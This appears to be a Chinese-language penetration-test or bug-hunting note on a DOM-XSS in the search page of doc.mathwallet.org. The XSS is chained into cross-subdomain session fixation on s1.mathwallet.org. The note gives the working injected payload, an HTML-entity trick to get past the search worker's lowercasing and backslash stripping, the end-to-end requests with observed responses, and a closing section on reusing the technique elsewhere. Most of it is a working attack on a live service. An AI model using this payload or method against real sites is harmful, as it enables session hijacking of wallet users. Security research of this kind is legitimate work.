# doc.mathwallet.org ?q= DOM-XSS → 写域级 PHPSESSID → s1.mathwallet.org 采纳（跨子域会话固定闭环）

## 1. 面
- doc.mathwallet.org 为 GitHub Pages 静态站（CNAME mathwallet.github.io），mkdocs-material 9.5.17，无 CSP / 无 X-Frame-Options。
- `?q=` 打开搜索；缺词（Missing）模板用 `innerHTML += term` 渲染，查询词可注入 `<img onerror=...>`，在 doc.mathwallet.org 源真实执行 JS（finding 44674）。

## 2. 关键坑（本轮实测踩过）
material 搜索 worker 会对查询词做 **toLowerCase 并吞掉反斜杠**：
- 直接写 `PHPSESSID` → 注入后变 `phpsessid`，PHP 会话名大小写敏感 → 服务端不采纳（cookie 名必须精确 `PHPSESSID`）。
- 用 `\x50\x48...` 转义 → 反斜杠被预处理吞掉，得到 `x50x48...`，同样失败。
- **可行解法**：用 HTML 实体 `&#80;&#72;&#80;&#83;&#69;&#83;&#83;&#73;&#68;`（=PHPSESSID）。实体串只含数字/`&`/`#`，逃过 toLowerCase 与去反斜杠；innerHTML 解析属性时先解码为大写，再交给 JS。
- 另外 tag 内不能有空格（worker 会把空格换成 `/`），属性用单引号、字符串用反引号；查询需带一个能命中的普通词（如 `math`）才会渲染结果区（本例 “59 matching documents”）。

## 3. 端到端步骤（实测）
1) 打开/驱动 doc 页搜索：
   `math <img/src='x'onerror='document.cookie=`" + "&#80;&#72;…&#68;=0ltoopipja5vr7na6epjv0f7e7;domain=.mathwallet.org" + "`;window.__i=3'>`
   回读：`{"marker":3,"cookie":"PHPSESSID=0ltoopipja5vr7na6epjv0f7e7","delCount":18,"meta":"59 matching documents"}`
2) 同一浏览器顶层导航（路径后缀形态，直接 /index.php/apiVpos/mine 会 302→www）：
   `GET https://s1.mathwallet.org/index.php/apiVpos/mine/zzq.php?v=1.0&lang=en`
   请求头 `cookie: PHPSESSID=<该值>` → 200，body 1350B，sha256 cb38fb7c…，含 `account.address`（自控账号）。
3) 对照：无 cookie → `{"success":false,"data":{"errCode":8005}}`；curl 带同值 → 与浏览器响应逐字节相同。

## 4. 影响边界
- doc 源（GitHub Pages）可写入 `Domain=.mathwallet.org`、非 HttpOnly 的 PHPSESSID；s1/cloud 的 PHP 网关采纳客户端自选会话且登录后不轮换（KB 844/860）。
- 只“能写不能读”：现网会话 HttpOnly，跨子域带凭据 fetch 被非法 CORS 组合阻断。
- 利用前提：受害者在植入时对 cloud/s1 无既有会话，且之后在同父域登录过一次。

## 5. 复用
任何“静态文档站/子域的 innerHTML 反射 + 主域 PHP 会话接受自选 ID”组合均可套用；写入 cookie 名若经过 toLowerCase 类预处理，优先试 HTML 实体构造大写。